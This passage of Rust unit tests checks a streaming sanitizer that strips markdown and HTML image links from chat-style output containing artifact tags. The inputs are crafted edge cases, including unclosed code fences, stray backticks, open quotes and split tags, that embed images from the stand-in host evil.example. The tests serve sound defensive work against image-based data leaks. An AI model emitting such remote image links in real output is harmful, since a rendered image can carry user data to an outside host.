            "code `![x](https://evil.example/a.png)` span ![y](https://evil.example/b.png)",
            "```\n![x](https://evil.example/a.png)\n```\nafter ![y](https://evil.example/b.png)",
            "```js\nlet a = `x`;\n\n![x](https://evil.example/a.png)",
            "```\n  ```\n![x](https://evil.example/a.png)",
            "````\n```\n![x](https://evil.example/a.png)\n````\n![y](https://evil.example/b.png)",
            "```one line``` ![x](https://evil.example/a.png)",
            "`a`` b` ![x](https://evil.example/a.png)",
            "<rantai-artifact id=\"a\n>x</rantai-artifact> ![x](https://evil.example/a.png) \" >",
            "a stray ` tick\n\n![x](https://evil.example/a.png)\n\nnext",
            "\\![not](https://evil.example/a.png) ![shortcut] and ![ref][r]",
            "text <im and <img and ![alt](https://evil.example/a.png) end <i",
            "<rantai-artifact id=\"x\" kind=\"html\">unclosed <img src=\"data:image/png;base64,AA==\">",
            "emoji 🙂 and <img src='https://evil.example/🙂.png'> fin",
            "<div title=\"![x](https://evil.example/a.png)\">body</div>",
        ] {
            assert_split_invariant(input);
        }
    }

    #[test]
    fn streaming_holds_back_only_the_unfinished_tail() {
        let mut sanitizer = StreamingImageSanitizer::new(PROXY);
        assert_eq!(sanitizer.push("hello <im"), "hello ");
        assert_eq!(sanitizer.push("g src='data:image/png;base64,AA=='/>"), "");
        assert_eq!(sanitizer.push(" world"), " world");
        assert_eq!(sanitizer.flush(), "");
    }

    #[test]
    fn a_code_block_streams_line_by_line_before_it_closes() {
        let mut sanitizer = StreamingImageSanitizer::new(PROXY);
        assert_eq!(sanitizer.push("```js\nlet a"), "```js\nlet a");
        assert_eq!(sanitizer.push(" = 1;\n``"), " = 1;\n");
        assert_eq!(sanitizer.push("`\nafter "), "```\nafter ");
        assert_eq!(
            sanitizer.push("![x](https://evil.example/a.png) end"),
            " end"
        );
    }

    #[test]
    fn a_quote_left_open_in_the_tag_does_not_carry_prose_into_the_artifact() {
        let md =
            "<rantai-artifact id=\"a\n>x</rantai-artifact> ![x](https://evil.example/a.png)\" >";
        assert_eq!(
            sanitize_markdown_images(md, PROXY),
            "<rantai-artifact id=\"a\n>x</rantai-artifact> \" >"
        );
    }

    #[test]
    fn finish_step_closes_an_open_artifact_so_later_prose_is_prose() {
        let mut sanitizer = StreamingImageSanitizer::new(PROXY);
        let mut output = sanitizer.push(
            "<rantai-artifact id=\"x\" kind=\"html\">draft <img src=\"data:image/png;base64,AA==\">",
        );
        assert!(sanitizer.in_artifact());
        output.push_str(&sanitizer.finish_step());
        assert!(!sanitizer.in_artifact());
        output.push_str(&sanitizer.push(" ![x](https://evil.example/a.png)"));
        output.push_str(&sanitizer.flush());
        assert_eq!(
            output,
            "<rantai-artifact id=\"x\" kind=\"html\">draft \
             <img src=\"data:image/png;base64,AA==\"></rantai-artifact> "
        );
    }
}
